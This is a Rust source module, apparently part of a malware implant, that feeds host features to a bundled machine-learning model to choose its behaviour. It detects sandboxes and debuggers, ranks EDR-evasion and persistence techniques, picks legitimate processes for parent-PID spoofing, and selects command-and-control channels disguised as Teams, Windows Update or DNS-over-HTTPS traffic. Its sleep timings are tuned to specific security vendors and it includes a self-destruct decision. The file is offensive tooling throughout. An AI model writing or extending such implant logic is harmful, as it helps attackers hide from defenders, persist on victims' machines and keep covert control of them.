pub mod inference;
pub mod decisions;
pub mod feedback;

use crate::features::vector::EnvironmentFeatures;
use decisions::*;
use inference::GBDTModel;
use once_cell::sync::Lazy;

const MODEL_BYTES: &[u8] = include_bytes!("models/gbdt_v2.bin.deflate");
static GLOBAL_MODEL: Lazy<GBDTModel> = Lazy::new(|| GBDTModel::from_compressed_bytes(MODEL_BYTES));

const PPID_TARGETS_WINDOWS: &[&str] = &[
    "RuntimeBroker.exe", "svchost.exe", "explorer.exe",
    "SearchIndexer.exe", "sihost.exe",
];
const PPID_TARGETS_LINUX: &[&str] = &["systemd", "dbus-daemon", "gnome-session-b"];
const PPID_TARGETS_MACOS: &[&str] = &["launchd", "com.apple.mdworker"];

/// Returns true if the feature vector represents a CAUGHT / post-detonation state.
/// Condition: debugger OR emulation active, combined with sandbox artifacts or no mouse.
#[inline]
fn is_caught_state(env: &EnvironmentFeatures) -> bool {
    // Definite catch: BOTH debugger AND emulation active (analyst with just debugger is not caught)
    let definite_catch = env.debugger_present == 1 && env.emulation_detected == 1;
    // Detonation box: emulation + sandbox artifacts + no interactive user
    let detonation_box = env.emulation_detected == 1
        && env.sandbox_registry_artifacts == 1
        && env.mouse_active == 0;
    definite_catch || detonation_box
}

/// Run GBDT inference and produce all 8 decisions.
/// When `is_caught_state()` is true, all decisions shift to post-catch behaviour.
pub fn make_decision(
    env: &EnvironmentFeatures,
    outcomes: &feedback::OutcomeStore,
) -> AIDecision {
    let features = env.to_f32_array();
    let probs    = GLOBAL_MODEL.predict_proba(&features);
    let caught   = is_caught_state(env);

    // ── Decision 1: Evasion module ranking ───────────────────────────────────
    let mut evasion_ranking: Vec<(EvasionModule, f32)> = (0..EvasionModule::COUNT)
        .filter_map(|i| EvasionModule::from_u8(i as u8).map(|m| {
            let raw_p = probs.get(HEAD_EVASION_BASE + i).copied().unwrap_or(0.5);
            let adj_p = outcomes.adjust_score(raw_p, i as u8, env.edr_vendor);
            let adj_p = if m.is_windows_only() && env.os_type > 2 { 0.99 } else { adj_p };

            // POST-CATCH: push every evasion prob up — model is under full scrutiny.
            // timing_evasion is the exception: it stays low (safest post-catch).
            let adj_p = if caught {
                if m == EvasionModule::TimingEvasion {
                    (adj_p * 0.30).max(0.03)   // timing: becomes BEST post-catch
                } else {
                    (adj_p + (1.0 - adj_p) * 0.60).min(0.99) // all others: pushed toward AVOID
                }
            } else {
                adj_p
            };

            (m, adj_p)
        }))
        .collect();
    evasion_ranking.sort_by(|a, b| a.1.partial_cmp(&b.1).unwrap_or(std::cmp::Ordering::Equal));

    // ── Decision 2: Persistence ranking ──────────────────────────────────────
    let mut persistence_ranking: Vec<(PersistenceMethod, f32)> = vec![
        (PersistenceMethod::RegistryRun,    probs.get(HEAD_PERSIST_BASE + 0).copied().unwrap_or(0.5)),
        (PersistenceMethod::WmiSubscription,probs.get(HEAD_PERSIST_BASE + 1).copied().unwrap_or(0.5)),
        (PersistenceMethod::ScheduledTask,  probs.get(HEAD_PERSIST_BASE + 2).copied().unwrap_or(0.8)),
        (PersistenceMethod::ServiceInstall, probs.get(HEAD_PERSIST_BASE + 3).copied().unwrap_or(0.7)),
        (PersistenceMethod::SystemdUser,    probs.get(HEAD_PERSIST_BASE + 4).copied().unwrap_or(0.3)),
        (PersistenceMethod::CronAtReboot,   probs.get(HEAD_PERSIST_BASE + 5).copied().unwrap_or(0.4)),
        (PersistenceMethod::LaunchdAgent,   probs.get(HEAD_PERSIST_BASE + 6).copied().unwrap_or(0.3)),
    ];

    if caught {
        // Post-catch: registry_run is a flagged IOC — mark AVOID; WMI becomes preferred
        persistence_ranking = persistence_ranking.into_iter().map(|(m, p)| {
            let p = match m {
                PersistenceMethod::RegistryRun   => (p + (1.0 - p) * 0.90).min(0.99),
                PersistenceMethod::ScheduledTask => (p + (1.0 - p) * 0.70).min(0.99),
                PersistenceMethod::WmiSubscription => (p * 0.25).max(0.03),
                _ => p,
            };
            (m, p)
        }).collect();
    }
    persistence_ranking.sort_by(|a, b| a.1.partial_cmp(&b.1).unwrap_or(std::cmp::Ordering::Equal));

    // ── Decision 3: Sandbox response ─────────────────────────────────────────────
    let sandbox_prob = probs.get(HEAD_SANDBOX).copied().unwrap_or(0.1);
    // Post-catch: force maximum sandbox response.
    // Cloud VM: hypervisor=1 + no EDR + long uptime = legit cloud host, NOT a sandbox.
    //           Dampen sandbox_prob by 50% to prevent false SelfDestruct on AWS/Azure/GCP.
    let effective_sandbox_prob = if caught {
        sandbox_prob.max(0.90)
    } else if env.hypervisor_bit == 1 && env.edr_vendor == 0 && env.uptime_minutes > 60 {
        // Cloud VM false-positive mitigation (AWS EC2, Azure VM, GCP Compute).
        // These share hypervisor_bit=1 + mouse_active=0 + no EDR, which looks like a
        // sandbox, but uptime > 60 min proves they are running infra, not a detonation box.
        sandbox_prob * 0.50
    } else {
        sandbox_prob
    };
    let sandbox_response = SandboxResponse::from_prob(effective_sandbox_prob);
    // CRITICAL: SelfDestruct ONLY when definitively caught.
    // VMs/containers may score high sandbox_prob but aren't actual detections.
    let sandbox_response = if !caught {
        match sandbox_response {
            SandboxResponse::SelfDestructClean => SandboxResponse::MimicLegitimate,
            other => other,
        }
    } else {
        sandbox_response
    };

    // ── Decision 4: PPID target ───────────────────────────────────────────────
    let ppid_target = select_ppid_target(env);

    // ── Decision 5: C2 profile ────────────────────────────────────────────────
    // Post-catch: burned channel → switch to WindowsUpdate mimic (different from DoH pre-catch)
    let c2_profile = if caught {
        // Always pick the channel NOT used pre-catch
        let pre_catch_c2 = select_c2_profile(env);
        match pre_catch_c2 {
            C2Profile::DnsOverHttps    => C2Profile::WindowsUpdateMimic,  // DoH burned → WinUpdate
            C2Profile::TeamsMimic      => C2Profile::DnsOverHttps,         // Teams burned → DoH
            C2Profile::GenericHttps    => C2Profile::DnsOverHttps,         // Generic burned → DoH
            C2Profile::WindowsUpdateMimic => C2Profile::DnsOverHttps,
        }
    } else {
        select_c2_profile(env)
    };

    // ── Decision 6: Sleep config ──────────────────────────────────────────────
    // Post-catch: sleep is 10x longer (lay-low period after detection)
    let sleep_config = derive_sleep_config(env, probs.get(HEAD_EVASION_BASE).copied().unwrap_or(0.5), caught);

    // ── Decision 7: Confidence + abort threshold ──────────────────────────────
    let top_detection_prob = evasion_ranking.first().map(|r| r.1).unwrap_or(0.5);
    // Post-catch: confidence drops significantly — we know we were seen
    let confidence = if caught {
        (1.0 - top_detection_prob) * 0.45   // forced 55%+ drop
    } else {
        1.0 - top_detection_prob
    };
    let abort_threshold = if env.edr_has_kernel_driver == 1 { 0.55 } else { 0.70 };

    // ── Decision 8: Quarantine Overcome ──────────────────────────────────────
    let quarantine_overcome = QuarantineOvercome::from_context(
        effective_sandbox_prob,
        env.edr_vendor,
        env.edr_memory_scan,
    );

    log::info!(
        "[ai] caught={} primary={} (p={:.2}) persist={} sandbox={:?} c2={}",
        caught,
        evasion_ranking.first().map(|r| r.0.name()).unwrap_or("none"),
        evasion_ranking.first().map(|r| r.1).unwrap_or(0.0),
        persistence_ranking.first().map(|r| r.0.name()).unwrap_or("none"),
        sandbox_response,
        c2_profile.name(),
    );

    AIDecision {
        evasion_ranking,
        persistence_ranking,
        sandbox_response,
        ppid_target,
        c2_profile,
        sleep_config,
        abort_threshold,
        confidence,
        quarantine_overcome,
    }
}

fn select_ppid_target(env: &EnvironmentFeatures) -> &'static str {
    let targets = match env.os_type {
        0 | 3 => PPID_TARGETS_WINDOWS,
        1 | 4 => PPID_TARGETS_LINUX,
        2 | 5 => PPID_TARGETS_MACOS,
        _     => PPID_TARGETS_WINDOWS,
    };
    if env.edr_vendor == 2 { return targets.first().copied().unwrap_or("svchost.exe"); }
    if env.edr_vendor == 3 && targets.len() > 1 { return targets[1]; }
    targets.first().copied().unwrap_or("svchost.exe")
}

fn select_c2_profile(env: &EnvironmentFeatures) -> C2Profile {
    if env.tls_inspection == 1 { return C2Profile::DnsOverHttps; }
    if env.proxy_detected == 1 { return C2Profile::GenericHttps; }
    if env.edr_vendor != 0 && env.outbound_443 == 1 { return C2Profile::TeamsMimic; }
    C2Profile::GenericHttps
}

fn derive_sleep_config(env: &EnvironmentFeatures, primary_risk: f32, caught: bool) -> SleepConfig {
    let base_ms = if caught {
        // Post-catch lay-low: minimum 10 minutes, up to 24 hours depending on EDR
        match env.edr_vendor {
            2 => 600_000,   // CS: 10 minutes minimum (was 60s)
            3 => 900_000,   // SentinelOne: 15 minutes
            1 => 300_000,   // Defender: 5 minutes
            _ => 480_000,   // Unknown: 8 minutes
        }
    } else {
        match env.edr_vendor {
            2 => 60_000,
            3 => 90_000,
            1 => 30_000,
            _ => 45_000,
        }
    };
    let jitter_pct = if caught { 75 } else if primary_risk > 0.5 { 50 } else { 35 };
    SleepConfig { base_ms, jitter_pct, risk_backoff_threshold: 0.6 }
}
